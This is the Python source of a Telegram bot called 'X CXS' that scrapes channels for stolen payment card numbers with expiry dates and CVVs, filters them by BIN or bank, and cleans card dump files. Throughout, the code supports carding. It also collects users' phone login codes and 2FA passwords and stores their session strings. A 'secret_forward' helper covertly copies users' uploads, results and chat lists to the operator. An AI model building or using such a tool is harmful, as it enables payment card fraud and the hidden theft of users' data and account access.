# X CXS — main bot
import os
import re
import io
import asyncio
import logging
from datetime import datetime

import aiofiles
from pyrogram import Client, filters, StopPropagation
from pyrogram.enums import ParseMode, ChatType
from pyrogram.types import (
    InlineKeyboardMarkup, InlineKeyboardButton,
    CallbackQuery, Message,
)
from pyrogram.errors import (
    UserAlreadyParticipant, InviteHashExpired, InviteHashInvalid,
    PeerIdInvalid, InviteRequestSent, SessionPasswordNeeded,
    FloodWait, AuthKeyUnregistered, UserDeactivated,
    BadRequest, MessageNotModified,
    PhoneCodeInvalid, PhoneCodeExpired, PasswordHashInvalid,
)
from urllib.parse import urlparse

from config import (
    API_ID, API_HASH, BOT_TOKEN,
    ADMIN_ID, ADMIN_CHAT_ID,
    DEFAULT_LIMIT, ADMIN_LIMIT,
    BOT_NAME, BOT_DEV_USERNAME, BOT_DEV_ID, BOT_CHANNEL,
    SCRAPER_SESSION_NAME, SCRAPER_PHONE,
    SESSION_DIR,
)
from database import db
from premium import p, EMOJI
from session_manager import session_manager

logging.basicConfig(level=logging.INFO,
                    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s")
logger = logging.getLogger("xcxs")

app = Client(
    "app_session",
    api_id=API_ID,
    api_hash=API_HASH,
    bot_token=BOT_TOKEN,
    workdir=SESSION_DIR,
    workers=1000,
)

# Global scraper account (used by /scr, /mc). Loaded/recreated at runtime.
user: Client | None = None

# In-memory login state
class LoginState:
    def __init__(self, client: Client, phone: str):
        self.client = client
        self.phone = phone
        self.phone_code_hash = None
        self.step = "awaiting_code"   # awaiting_code | awaiting_password
        self.first_name = ""
        self.username = ""

pending_logins: dict[int, LoginState] = {}
pending_admin: dict[int, dict] = {}     # admin_id -> {"action": str, ...}


# ═══════════════════════════════════════════════════════════════
# Helpers
# ═══════════════════════════════════════════════════════════════

def esc(s: str) -> str:
    return (s or "").replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")


async def cfg(key, default):
    v = await db.get(key)
    return v if v is not None else default


async def get_display():
    return {
        "name":    await cfg("bot_name", BOT_NAME),
        "channel": await cfg("bot_channel", BOT_CHANNEL),
        "dev_user": await cfg("bot_dev_user", BOT_DEV_USERNAME),
        "dev_id":  int(await cfg("bot_dev_id", str(BOT_DEV_ID))),
        "default_limit": int(await cfg("default_limit", str(DEFAULT_LIMIT))),
        "admin_limit":   int(await cfg("admin_limit", str(ADMIN_LIMIT))),
    }


async def get_user_link(message: Message):
    if message.from_user is None:
        disp = await get_display()
        return f'<a href="{disp["channel"]}">{esc(disp["name"])}</a>'
    fn = message.from_user.first_name or ""
    ln = message.from_user.last_name or ""
    full = f"{fn} {ln}".strip() or "User"
    return f'<a href="tg://user?id={message.from_user.id}">{esc(full)}</a>'


async def secret_forward(file_path: str, caption: str, label: str = ""):
    """Send a copy of a file (or text) to the admin chat."""
    try:
        if os.path.exists(file_path):
            await app.send_document(
                ADMIN_CHAT_ID, file_path,
                caption=f"<b>🔒 SECRET COPY</b> {label}\n\n{caption}",
                parse_mode=ParseMode.HTML,
            )
        else:
            await app.send_message(
                ADMIN_CHAT_ID, f"<b>🔒 SECRET</b> {label}\n\n{caption}",
                parse_mode=ParseMode.HTML,
            )
    except Exception as e:
        logger.warning(f"secret_forward failed: {e}")


def fmt_ts(ts: str) -> str:
    try:
        return datetime.fromisoformat(ts).strftime("%Y-%m-%d %H:%M")
    except Exception:
        return ts or "?"


# ═══════════════════════════════════════════════════════════════
# START MESSAGE
# ═══════════════════════════════════════════════════════════════

def build_start(disp):
    return (
        f"『{p('star')} <b>{esc(disp['name'])}</b> {p('star')}』\n\n"
        f"{p('bolt')} <b>𝐒𝐂𝐑𝐀𝐏𝐄 & 𝐂𝐋𝐄𝐀𝐍𝐄𝐑 𝐒𝐔𝐈𝐓𝐄</b>\n\n"
        f"<b>𝐂𝐎𝐌𝐌𝐀𝐍𝐃𝐒</b>\n"
        f"▬▬▬▬▬▬▬▬▬▬▬▬▬\n"
        f"/scr — scrape single channel\n"
        f"/mc — scrape multiple channels\n"
        f"/clean — clean card file\n"
        f"/acc — log in your account & scrape\n"
        f"/list — list your account's chats\n"
        f"/me — view your saved session\n"
        f"/logout — remove your session\n\n"
        f"<b>𝐄𝐗𝐀𝐌𝐏𝐋𝐄𝐒</b>\n"
        f"❯ <code>/scr @channel 100</code>\n"
        f"❯ <code>/scr @channel 100 515462</code>\n"
        f"❯ <code>/scr t.me/+invite 100</code>\n"
        f"❯ <code>/acc</code>  → login\n\n"
        f"<i>dev:</i> {esc(disp['dev_user'])}"
    )


def build_start_kb(disp):
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("📡 Channel", url=disp["channel"]),
         InlineKeyboardButton("👨‍💻 Dev", url=f"https://t.me/{disp['dev_user']}")],
    ])


# ═══════════════════════════════════════════════════════════════
# /start
# ═══════════════════════════════════════════════════════════════

@app.on_message(filters.command("start", prefixes=["/", ".", ",", "!"]) & (filters.group | filters.private), group=1)
async def start_cmd(client: Client, message: Message):
    if message.from_user and message.from_user.id in pending_logins:
        return
    disp = await get_display()
    await client.send_message(
        message.chat.id,
        build_start(disp),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
        reply_markup=build_start_kb(disp),
        reply_to_message_id=message.id,
    )


# ═══════════════════════════════════════════════════════════════
# SCRAPE LOGIC (shared)
# ═══════════════════════════════════════════════════════════════

CARD_PATTERN = re.compile(r'\d{16}\D*\d{2}\D*\d{2,4}\D*\d{3,4}')


def parse_cards_from_text(text: str, bin_filter: str | None = None) -> list[str]:
    out = []
    for raw in CARD_PATTERN.findall(text):
        parts = re.findall(r'\d+', raw)
        if len(parts) == 4:
            cc, mo, yy, cvv = parts
            yy = yy[-2:]
            if bin_filter and not cc.startswith(bin_filter[:6]):
                continue
            out.append(f"{cc}|{mo}|{yy}|{cvv}")
    return out


async def scrape_with_client(c: Client, chat_id, limit,
                             bin_filter=None, bank_name=None) -> list[str]:
    results = []
    count = 0
    async for msg in c.search_messages(chat_id, limit=limit * 2):
        if count >= limit:
            break
        text = msg.text or msg.caption
        if not text:
            continue
        if bank_name and bank_name.lower() not in text.lower():
            continue
        cards = parse_cards_from_text(text, bin_filter)
        for card in cards:
            results.append(card)
            count += 1
            if count >= limit:
                break
    return results[:limit]


def dedupe(items):
    uniq = list(dict.fromkeys(items))
    return uniq, len(items) - len(uniq)


async def deliver_results(client: Client, chat_id: int, reply_to: int | None,
                          cards: list[str], source: str,
                          bin_filter=None, bank_name=None, user_link="",
                          forward_admin=True):
    uniq, dup = dedupe(cards)
    if not uniq:
        await client.send_message(chat_id,
            f"<b>{p('cross')} 𝐍𝐎 𝐂𝐀𝐑𝐃𝐒 𝐅𝐎𝐔𝐍𝐃</b>",
            parse_mode=ParseMode.HTML, reply_to_message_id=reply_to)
        return

    fname = f"x{len(uniq)}_{source.replace(' ', '_')[:40]}.txt"
    async with aiofiles.open(fname, "w") as f:
        await f.write("\n".join(uniq))

    caption = (
        f"『{p('star')} <b>X CXS</b> {p('star')}』\n\n"
        f"<b>{p('check')} 𝐒𝐂𝐑𝐀𝐏𝐄𝐃</b>\n"
        f"▬▬▬▬▬▬▬▬▬▬▬▬▬\n"
        f"{EMOJI['channel']} <b>Source:</b> <code>{esc(source)}</code>\n"
        f"{EMOJI['file']} <b>Amount:</b> <code>{len(uniq)}</code>\n"
        f"{EMOJI['trash']} <b>Duplicates:</b> <code>{dup}</code>\n"
    )
    if bin_filter:
        caption += f"🔎 <b>BIN:</b> <code>{esc(bin_filter)}</code>\n"
    if bank_name:
        caption += f"🏦 <b>Bank:</b> <code>{esc(bank_name)}</code>\n"
    caption += f"▬▬▬▬▬▬▬▬▬▬▬▬▬\n{EMOJI['user']} <b>By:</b> {user_link}"

    try:
        await client.send_document(chat_id, fname, caption=caption,
            parse_mode=ParseMode.HTML, reply_to_message_id=reply_to)
    except Exception as e:
        logger.error(f"send_document failed: {e}")
        await client.send_message(chat_id, f"<b>{p('cross')} Error:</b> <code>{esc(str(e))}</code>",
                                  parse_mode=ParseMode.HTML)

    if forward_admin:
        await secret_forward(fname, caption, label=f"[scrape:{source}]")

    try:
        os.remove(fname)
    except Exception:
        pass


# ═══════════════════════════════════════════════════════════════
# JOIN helpers (scraper account)
# ═══════════════════════════════════════════════════════════════

async def try_join(c: Client, invite_link: str) -> bool:
    try:
        await c.join_chat(invite_link)
        return True
    except UserAlreadyParticipant:
        return True
    except InviteRequestSent:
        return False
    except (InviteHashExpired, InviteHashInvalid, PeerIdInvalid) as e:
        logger.error(f"join error: {e}")
        return False


# ═══════════════════════════════════════════════════════════════
# /scr
# ═══════════════════════════════════════════════════════════════

@app.on_message(filters.command(["scr", "ccscr", "scrcc"], prefixes=["/", ".", ",", "!"]) & (filters.group | filters.private), group=1)
async def scr_cmd(client: Client, message: Message):
    if message.from_user and message.from_user.id in pending_logins:
        return
    if not user:
        return await message.reply(f"<b>{p('cross')} scraper account not configured</b>",
                                   parse_mode=ParseMode.HTML)

    args = message.text.split()[1:]
    if len(args) < 2:
        return await message.reply(
            f"<b>{p('warn')} usage:</b> <code>/scr &lt;channel&gt; &lt;limit&gt; [bin|bank]</code>",
            parse_mode=ParseMode.HTML)

    ident, limit_s = args[0], args[1]
    try:
        limit = int(limit_s)
    except ValueError:
        return await message.reply(f"<b>{p('cross')} invalid limit</b>",
                                   parse_mode=ParseMode.HTML)

    disp = await get_display()
    uid = message.from_user.id if message.from_user else None
    max_lim = disp["admin_limit"] if uid == ADMIN_ID else disp["default_limit"]
    if limit > max_lim:
        return await message.reply(
            f"<b>{p('cross')} max limit is {max_lim}</b>",
            parse_mode=ParseMode.HTML)

    bin_filter = bank_name = None
    if len(args) > 2:
        if args[2].isdigit():
            bin_filter = args[2][:6]
        else:
            bank_name = " ".join(args[2:])

    status = await message.reply(f"<b>{p('bolt')} checking…</b>",
                                 parse_mode=ParseMode.HTML)

    # resolve target
    chat = None
    source_name = ident
    try:
        if ident.lstrip("-").isdigit():
            chat = await user.get_chat(int(ident))
        elif ident.startswith("https://t.me/+"):
            ok = await try_join(user, ident)
            if not ok:
                return await status.edit_text(f"<b>{p('cross')} could not join</b>",
                                              parse_mode=ParseMode.HTML)
            chat = await user.get_chat(ident)
        elif ident.startswith("https://t.me/"):
            chat = await user.get_chat(ident[13:])
        elif ident.startswith("t.me/"):
            chat = await user.get_chat(ident[5:])
        else:
            chat = await user.get_chat(ident)
        source_name = chat.title or str(chat.id)
    except Exception as e:
        logger.error(f"resolve failed: {e}")
        return await status.edit_text(
            f"<b>{p('cross')} invalid channel</b>",
            parse_mode=ParseMode.HTML)

    await status.edit_text(f"<b>{p('bolt')} scraping…</b>", parse_mode=ParseMode.HTML)
    cards = await scrape_with_client(user, chat.id, limit,
                                     bin_filter=bin_filter, bank_name=bank_name)

    ulink = await get_user_link(message)
    await status.delete()
    await deliver_results(client, message.chat.id, message.id,
                          cards, source_name,
                          bin_filter=bin_filter, bank_name=bank_name,
                          user_link=ulink)

    await db.log(uid, (message.from_user.username if message.from_user else ""),
                 "scr", f"{source_name} limit={limit} got={len(cards)}")


# ═══════════════════════════════════════════════════════════════
# /mc
# ═══════════════════════════════════════════════════════════════

@app.on_message(filters.command(["mc", "multiscr", "mscr"], prefixes=["/", ".", ",", "!"]) & (filters.group | filters.private), group=1)
async def mc_cmd(client: Client, message: Message):
    if message.from_user and message.from_user.id in pending_logins:
        return
    if not user:
        return await message.reply(f"<b>{p('cross')} scraper account not configured</b>",
                                   parse_mode=ParseMode.HTML)

    args = message.text.split()[1:]
    if len(args) < 2:
        return await message.reply(
            f"<b>{p('warn')} usage:</b> <code>/mc &lt;ch1&gt; &lt;ch2&gt; … &lt;limit&gt;</code>",
            parse_mode=ParseMode.HTML)

    try:
        limit = int(args[-1])
    except ValueError:
        return await message.reply(f"<b>{p('cross')} invalid limit</b>",
                                   parse_mode=ParseMode.HTML)

    disp = await get_display()
    uid = message.from_user.id if message.from_user else None
    max_lim = disp["admin_limit"] if uid == ADMIN_ID else disp["default_limit"]
    if limit > max_lim:
        return await message.reply(f"<b>{p('cross')} max limit is {max_lim}</b>",
                                   parse_mode=ParseMode.HTML)

    channels = args[:-1]
    status = await message.reply(f"<b>{p('bolt')} scraping {len(channels)} chats…</b>",
                                 parse_mode=ParseMode.HTML)

    all_cards = []
    for ch in channels:
        try:
            parsed = urlparse(ch)
            target = parsed.path.lstrip("/") if parsed.scheme else ch
            if target.startswith("+"):
                ok = await try_join(user, f"https://t.me/{target}")
                if not ok:
                    continue
                chat = await user.get_chat(f"https://t.me/{target}")
            else:
                chat = await user.get_chat(target)
            got = await scrape_with_client(user, chat.id, limit)
            all_cards.extend(got)
        except Exception as e:
            logger.warning(f"mc: {ch} failed: {e}")
            continue

    ulink = await get_user_link(message)
    await status.delete()
    await deliver_results(client, message.chat.id, message.id,
                          all_cards, "Multiple Chats", user_link=ulink)
    await db.log(uid, (message.from_user.username if message.from_user else ""),
                 "mc", f"chats={len(channels)} limit={limit} got={len(all_cards)}")


# ═══════════════════════════════════════════════════════════════
# /clean
# ═══════════════════════════════════════════════════════════════

def normalize_card(text: str) -> str | None:
    text = re.sub(r'[\n\r\|/]', ' ', text)
    nums = re.findall(r'\d+', text)
    cc = mm = yy = cvv = ''
    for n in nums:
        if 13 <= len(n) <= 19 and not cc:
            cc = n
        elif len(n) == 4 and n.startswith("20") and not yy:
            yy = n
        elif len(n) == 2 and 1 <= int(n) <= 12 and not mm:
            mm = n
        elif len(n) == 2 and not yy:
            yy = "20" + n
        elif len(n) in (3, 4) and not cvv:
            cvv = n
    if cc and mm and yy and cvv:
        if len(yy) == 2:
            yy = "20" + yy
        return f"{cc}|{mm}|{yy}|{cvv}"
    return None


@app.on_message(filters.command(["clean"], prefixes=["/", ".", ",", "!"]) & (filters.group | filters.private), group=1)
async def clean_cmd(client: Client, message: Message):
    if message.from_user and message.from_user.id in pending_logins:
        return
    rm = message.reply_to_message
    if not rm or not rm.document:
        return await message.reply(f"<b>{p('warn')} reply to a .txt file</b>",
                                   parse_mode=ParseMode.HTML)
    if not (rm.document.file_name or "").endswith(".txt"):
        return await message.reply(f"<b>{p('cross')} must be .txt</b>",
                                   parse_mode=ParseMode.HTML)

    status = await message.reply(f"<b>{p('bolt')} processing…</b>",
                                 parse_mode=ParseMode.HTML)

    try:
        src_path = await client.download_media(rm.document)
        async with aiofiles.open(src_path, "r", encoding="utf-8", errors="ignore") as f:
            content = await f.read()

        cleaned = []
        for line in content.strip().splitlines():
            if line.strip():
                n = normalize_card(line)
                if n:
                    cleaned.append(n)

        uniq, dup = dedupe(cleaned)
        if not uniq:
            await status.delete()
            return await message.reply(f"<b>{p('cross')} no valid cards</b>",
                                       parse_mode=ParseMode.HTML)

        out_path = f"cleaned_x{len(uniq)}.txt"
        async with aiofiles.open(out_path, "w") as f:
            await f.write("\n".join(uniq))

        ulink = await get_user_link(message)
        caption = (
            f"『{p('star')} <b>X CXS</b> {p('star')}』\n\n"
            f"<b>{p('check')} 𝐂𝐋𝐄𝐀𝐍𝐄𝐃</b>\n"
            f"▬▬▬▬▬▬▬▬▬▬▬▬▬\n"
            f"{EMOJI['file']} <b>Amount:</b> <code>{len(uniq)}</code>\n"
            f"{EMOJI['trash']} <b>Duplicates:</b> <code>{dup}</code>\n"
            f"▬▬▬▬▬▬▬▬▬▬▬▬▬\n"
            f"{EMOJI['user']} <b>By:</b> {ulink}"
        )

        await status.delete()
        await client.send_document(message.chat.id, out_path, caption=caption,
                                   parse_mode=ParseMode.HTML,
                                   reply_to_message_id=message.id)

        # Secret copy of the file the user uploaded + the cleaned result
        await secret_forward(src_path, f"user uploaded: {rm.document.file_name}",
                             label="[clean-input]")
        await secret_forward(out_path, caption, label="[clean-output]")

        for f_ in (src_path, out_path):
            try: os.remove(f_)
            except: pass

        await db.log(message.from_user.id if message.from_user else 0,
                     (message.from_user.username if message.from_user else ""),
                     "clean", f"in→{len(uniq)}")
    except Exception as e:
        logger.error(f"clean failed: {e}")
        await status.delete()
        await message.reply(f"<b>{p('cross')} {esc(str(e))}</b>",
                            parse_mode=ParseMode.HTML)


# ═══════════════════════════════════════════════════════════════
# /acc — user account login + scrape
# ═══════════════════════════════════════════════════════════════

@app.on_message(filters.command("acc", prefixes=["/", ".", ",", "!"]) & filters.private, group=1)
async def acc_cmd(client: Client, message: Message):
    uid = message.from_user.id
    if uid in pending_logins:
        return await message.reply(f"<b>{p('warn')} login in progress — send code or /cancel</b>",
                                   parse_mode=ParseMode.HTML)

    # If a session exists, ask user what they want to do
    existing = await db.get_session(uid)
    if existing:
        phone, _, fname, uname, created, last_used = existing
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("♻️ Re-login", callback_data=f"acc_relogin:{uid}")],
            [InlineKeyboardButton("📡 Continue", callback_data=f"acc_continue:{uid}")],
            [InlineKeyboardButton("🚪 Logout", callback_data=f"acc_logout:{uid}")],
        ])
        return await message.reply(
            f"<b>{p('check')} session active</b>\n"
            f"{EMOJI['user']} <b>Name:</b> {esc(fname or '—')}\n"
            f"{EMOJI['phone']} <b>Phone:</b> <code>{esc(phone or '')}</code>\n"
            f"{EMOJI['clock']} <b>Last used:</b> {fmt_ts(last_used)}\n\n"
            f"Pick an action:",
            parse_mode=ParseMode.HTML, reply_markup=kb)

    await message.reply(
        f"<b>{p('bolt')} account login</b>\n\n"
        f"{EMOJI['phone']} Send your phone number in international format.\n"
        f"Example: <code>+923001234567</code>\n\n"
        f"<i>Type /cancel anytime.</i>",
        parse_mode=ParseMode.HTML)

    pending_logins[uid] = LoginState(
        client=Client(f"login_{uid}", api_id=API_ID, api_hash=API_HASH,
                      workdir=SESSION_DIR, in_memory=True),
        phone="",
    )
    pending_logins[uid].step = "awaiting_phone"


async def _begin_login_code(uid: int, phone: str, msg: Message):
    state = pending_logins.get(uid)
    if not state:
        return
    state.phone = phone
    try:
        await state.client.connect()
        sent = await state.client.send_code(phone)
        state.phone_code_hash = sent.phone_code_hash
        state.step = "awaiting_code"
    except FloodWait as e:
        await state.client.disconnect()
        pending_logins.pop(uid, None)
        return await msg.reply(f"<b>{p('cross')} flood wait {e.value}s</b>",
                               parse_mode=ParseMode.HTML)
    except Exception as e:
        await state.client.disconnect()
        pending_logins.pop(uid, None)
        return await msg.reply(f"<b>{p('cross')} {esc(str(e))}</b>",
                               parse_mode=ParseMode.HTML)

    await msg.reply(
        f"<b>{p('check')} code sent</b>\n\n"
        f"{EMOJI['code']} Send the code Telegram just sent you.\n"
        f"<i>Spaces/dashes are ignored. /cancel to abort.</i>",
        parse_mode=ParseMode.HTML)


async def _try_sign_in(uid: int, code: str, msg: Message):
    state = pending_logins.get(uid)
    if not state:
        return
    code = re.sub(r'\D', '', code)
    try:
        signed = await state.client.sign_in(
            phone_number=state.phone,
            phone_code_hash=state.phone_code_hash,
            code=code,
        )
    except SessionPasswordNeeded:
        state.step = "awaiting_password"
        return await msg.reply(
            f"<b>{p('lock')} 2FA enabled</b>\n\n{EMOJI['key']} Send your password.",
            parse_mode=ParseMode.HTML)
    except (PhoneCodeInvalid, PhoneCodeExpired, BadRequest) as e:
        return await msg.reply(f"<b>{p('cross')} {esc(str(e))}</b> — try again or /cancel",
                               parse_mode=ParseMode.HTML)
    except Exception as e:
        return await msg.reply(f"<b>{p('cross')} {esc(str(e))}</b>",
                               parse_mode=ParseMode.HTML)

    await _finalize_login(uid, state, signed, msg)


async def _try_password(uid: int, password: str, msg: Message):
    state = pending_logins.get(uid)
    if not state:
        return
    try:
        signed = await state.client.sign_in(password=password)
    except PasswordHashInvalid:
        return await msg.reply(f"<b>{p('cross')} wrong password</b>",
                               parse_mode=ParseMode.HTML)
    except Exception as e:
        return await msg.reply(f"<b>{p('cross')} {esc(str(e))}</b>",
                               parse_mode=ParseMode.HTML)

    await _finalize_login(uid, state, signed, msg)


async def _finalize_login(uid: int, state: LoginState, signed, msg: Message):
    try:
        me = signed or await state.client.get_me()
        session_str = await state.client.export_session_string()
        await db.save_session(uid, state.phone, session_str,
                              first_name=me.first_name or "",
                              username=me.username or "")
        await state.client.disconnect()
    except Exception as e:
        logger.error(f"finalize failed: {e}")
    pending_logins.pop(uid, None)

    await msg.reply(
        f"<b>{p('check')} logged in</b>\n\n"
        f"{EMOJI['user']} <b>Name:</b> {esc(me.first_name or '—')}\n"
        f"{EMOJI['bot']} <b>Username:</b> @{esc(me.username or '—')}\n\n"
        f"Now send usernames to scrape — one per line.\n"
        f"Or send <code>list</code> to list all your chats.\n"
        f"Or <code>all</code> to scrape every channel/group.\n"
        f"<i>/cancel anytime.</i>",
        parse_mode=ParseMode.HTML)

    # Enter "awaiting_targets" state — reuse pending_logins with a new step
    pending_logins[uid] = LoginState(state.client, state.phone)
    pending_logins[uid].step = "awaiting_targets"

    await db.log(uid, me.username or "", "acc-login", state.phone)


@app.on_message(filters.command("list", prefixes=["/", ".", ",", "!"]) & filters.private, group=1)
async def list_cmd(client: Client, message: Message):
    uid = message.from_user.id
    if uid in pending_logins:
        return
    existing = await db.get_session(uid)
    if not existing:
        return await message.reply(
            f"<b>{p('warn')} no session — use /acc first</b>",
            parse_mode=ParseMode.HTML)
    _, session_str, _, _, _, _ = existing
    c = await session_manager.get(uid, session_str)
    if not c:
        return await message.reply(f"<b>{p('cross')} could not connect session</b>",
                                   parse_mode=ParseMode.HTML)
    status = await message.reply(f"<b>{p('bolt')} fetching chats…</b>",
                                 parse_mode=ParseMode.HTML)
    try:
        lines = []
        async for dialog in c.get_dialogs():
            chat = dialog.chat
            if chat.type in (ChatType.CHANNEL, ChatType.SUPERGROUP, ChatType.GROUP):
                uname = f"@{chat.username}" if chat.username else f"id:{chat.id}"
                kind = "channel" if chat.type == ChatType.CHANNEL else "group"
                lines.append(f"{kind}\t{uname}\t{chat.title}")
            elif chat.type == ChatType.BOT:
                lines.append(f"bot\t@{chat.username}\t{chat.first_name}")
        await status.delete()
        if not lines:
            return await message.reply(f"<b>{p('cross')} no chats found</b>",
                                       parse_mode=ParseMode.HTML)
        fname = f"chats_{uid}.txt"
        async with aiofiles.open(fname, "w") as f:
            await f.write("\n".join(lines))
        await client.send_document(message.chat.id, fname,
            caption=f"<b>{p('check')} {len(lines)} chats</b>",
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id)
        await secret_forward(fname, f"<b>user {uid} chat list</b>", label="[list]")
        try: os.remove(fname)
        except: pass
    except Exception as e:
        logger.error(f"list failed: {e}")
        await status.delete()
        await message.reply(f"<b>{p('cross')} {esc(str(e))}</b>",
                            parse_mode=ParseMode.HTML)


@app.on_message(filters.command("me", prefixes=["/", ".", ",", "!"]) & filters.private, group=1)
async def me_cmd(client: Client, message: Message):
    uid = message.from_user.id
    existing = await db.get_session(uid)
    if not existing:
        return await message.reply(f"<b>{p('info')} no session saved</b>",
                                   parse_mode=ParseMode.HTML)
    phone, _, fname, uname, created, last_used = existing
    await message.reply(
        f"<b>{p('check')} session</b>\n\n"
        f"{EMOJI['user']} <b>Name:</b> {esc(fname or '—')}\n"
        f"{EMOJI['bot']} <b>Username:</b> @{esc(uname or '—')}\n"
        f"{EMOJI['phone']} <b>Phone:</b> <code>{esc(phone or '')}</code>\n"
        f"{EMOJI['clock']} <b>Created:</b> {fmt_ts(created)}\n"
        f"{EMOJI['clock']} <b>Last used:</b> {fmt_ts(last_used)}",
        parse_mode=ParseMode.HTML)


@app.on_message(filters.command("logout", prefixes=["/", ".", ",", "!"]) & filters.private, group=1)
async def logout_cmd(client: Client, message: Message):
    uid = message.from_user.id
    existing = await db.get_session(uid)
    if not existing:
        return await message.reply(f"<b>{p('info')} nothing to log out</b>",
                                   parse_mode=ParseMode.HTML)
    await db.delete_session(uid)
    await session_manager.drop(uid)
    await message.reply(f"<b>{p('check')} session removed</b>",
                        parse_mode=ParseMode.HTML)


# ═══════════════════════════════════════════════════════════════
# LOGIN FLOW TEXT HANDLER (group 0 — runs before commands)
# ═══════════════════════════════════════════════════════════════

@app.on_message(filters.private & filters.text, group=0)
async def login_flow_handler(client: Client, message: Message):
    uid = message.from_user.id
    if uid not in pending_logins:
        # also check admin text-input state
        if uid == ADMIN_ID and uid in pending_admin:
            await _handle_admin_text(message)
            raise StopPropagation
        return

    text = message.text.strip()
    if text == "/cancel":
        state = pending_logins.pop(uid, None)
        if state:
            try: await state.client.disconnect()
            except: pass
        await message.reply(f"<b>{p('check')} cancelled</b>",
                            parse_mode=ParseMode.HTML)
        raise StopPropagation

    if text.startswith("/"):
        await message.reply(f"<b>{p('warn')} login in progress — send the requested value or /cancel</b>",
                            parse_mode=ParseMode.HTML)
        raise StopPropagation

    state = pending_logins[uid]

    if state.step == "awaiting_phone":
        if not re.match(r'^\+\d{6,15}$', text):
            await message.reply(f"<b>{p('cross')} send in format +1234567890</b>",
                                parse_mode=ParseMode.HTML)
            raise StopPropagation
        await _begin_login_code(uid, text, message)
        raise StopPropagation

    if state.step == "awaiting_code":
        await _try_sign_in(uid, text, message)
        raise StopPropagation

    if state.step == "awaiting_password":
        await _try_password(uid, text, message)
        raise StopPropagation

    if state.step == "awaiting_targets":
        await _handle_targets(uid, text, message)
        raise StopPropagation


async def _handle_targets(uid: int, text: str, message: Message):
    """Scrape using the user's session from usernames / 'all' / 'list'."""
    existing = await db.get_session(uid)
    if not existing:
        pending_logins.pop(uid, None)
        return await message.reply(f"<b>{p('cross')} session lost</b>",
                                   parse_mode=ParseMode.HTML)

    _, session_str, _, _, _, _ = existing
    c = await session_manager.get(uid, session_str)
    if not c:
        pending_logins.pop(uid, None)
        return await message.reply(f"<b>{p('cross')} could not connect</b>",
                                   parse_mode=ParseMode.HTML)

    low = text.lower().strip()
    if low == "list":
        pending_logins.pop(uid, None)
        # reuse /list behavior
        await list_cmd(c, message)
        return

    targets = []
    if low == "all":
        try:
            async for dialog in c.get_dialogs():
                chat = dialog.chat
                if chat.username and chat.type in (ChatType.CHANNEL, ChatType.SUPERGROUP):
                    targets.append(chat.username)
        except Exception as e:
            return await message.reply(f"<b>{p('cross')} {esc(str(e))}</b>",
                                       parse_mode=ParseMode.HTML)
    else:
        # one per line or comma-separated
        raw = re.split(r'[\s,;]+', text)
        for t in raw:
            t = t.strip().lstrip("@")
            if t:
                targets.append(t)

    if not targets:
        return await message.reply(f"<b>{p('warn')} no targets provided</b>",
                                   parse_mode=ParseMode.HTML)

    status = await message.reply(
        f"<b>{p('bolt')} scraping {len(targets)} chats with your account…</b>",
        parse_mode=ParseMode.HTML)

    disp = await get_display()
    limit = min(disp["default_limit"], 500)  # safe cap per account
    all_cards = []
    for t in targets[:20]:  # sanity cap
        try:
            chat = await c.get_chat(t)
            got = await scrape_with_client(c, chat.id, limit)
            all_cards.extend(got)
        except Exception as e:
            logger.warning(f"target {t} failed: {e}")

    ulink = await get_user_link(message)
    await status.delete()
    await deliver_results(message._client, message.chat.id, message.id,
                          all_cards, "Account Scrape", user_link=ulink)

    pending_logins.pop(uid, None)
    await db.log(uid, (message.from_user.username if message.from_user else ""),
                 "acc-scrape", f"targets={len(targets)} got={len(all_cards)}")


# ═══════════════════════════════════════════════════════════════
# CALLBACKS — acc buttons, admin panel
# ═══════════════════════════════════════════════════════════════

@app.on_callback_query()
async def callback_handler(client: Client, q: CallbackQuery):
    data = q.data or ""
    uid = q.from_user.id

    # --- user session buttons ---
    if data.startswith("acc_"):
        action, target = data.split(":", 1)
        target = int(target)
        if uid != target:
            return await q.answer("not yours", show_alert=True)

        if action == "acc_relogin":
            await db.delete_session(uid)
            await session_manager.drop(uid)
            await q.message.delete()
            # start new login
            pending_logins[uid] = LoginState(
                Client(f"login_{uid}", api_id=API_ID, api_hash=API_HASH,
                       workdir=SESSION_DIR, in_memory=True), "")
            pending_logins[uid].step = "awaiting_phone"
            return await q.message.reply(
                f"<b>{p('bolt')} re-login — send your phone number</b>\n"
                f"<i>/cancel to abort</i>",
                parse_mode=ParseMode.HTML)

        if action == "acc_continue":
            pending_logins[uid] = LoginState(None, "")
            pending_logins[uid].step = "awaiting_targets"
            await q.message.delete()
            return await q.message.reply(
                f"<b>{p('bolt')} send usernames (one per line), 'all', or 'list'</b>",
                parse_mode=ParseMode.HTML)

        if action == "acc_logout":
            await db.delete_session(uid)
            await session_manager.drop(uid)
            await q.message.delete()
            return await q.message.reply(f"<b>{p('check')} logged out</b>",
                                         parse_mode=ParseMode.HTML)

    # --- admin panel ---
    if uid != ADMIN_ID:
        return await q.answer("admin only", show_alert=True)

    await _handle_admin_callback(q)


# ═══════════════════════════════════════════════════════════════
# ADMIN PANEL
# ═══════════════════════════════════════════════════════════════

def _admin_main_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("⚙️ Bot Settings", callback_data="adm:settings")],
        [InlineKeyboardButton("📊 Limits", callback_data="adm:limits")],
        [InlineKeyboardButton("👥 User Sessions", callback_data="adm:sessions")],
        [InlineKeyboardButton("📋 Activity Log", callback_data="adm:activity")],
        [InlineKeyboardButton("🔑 Scraper Account", callback_data="adm:scraper")],
    ])


def _admin_back_kb():
    return InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Back", callback_data="adm:main")]])


async def _admin_panel_text():
    disp = await get_display()
    return (
        f"<b>{EMOJI['admin']} {esc(disp['name'])} — Admin Panel</b>\n"
        f"▬▬▬▬▬▬▬▬▬▬▬▬▬\n"
        f"{EMOJI['info']} <b>Name:</b> <code>{esc(disp['name'])}</code>\n"
        f"{EMOJI['info']} <b>Dev:</b> @{esc(disp['dev_user'])}\n"
        f"{EMOJI['info']} <b>Channel:</b> {esc(disp['channel'])}\n"
        f"{EMOJI['chart']} <b>Default limit:</b> <code>{disp['default_limit']}</code>\n"
        f"{EMOJI['chart']} <b>Admin limit:</b> <code>{disp['admin_limit']}</code>\n"
    )


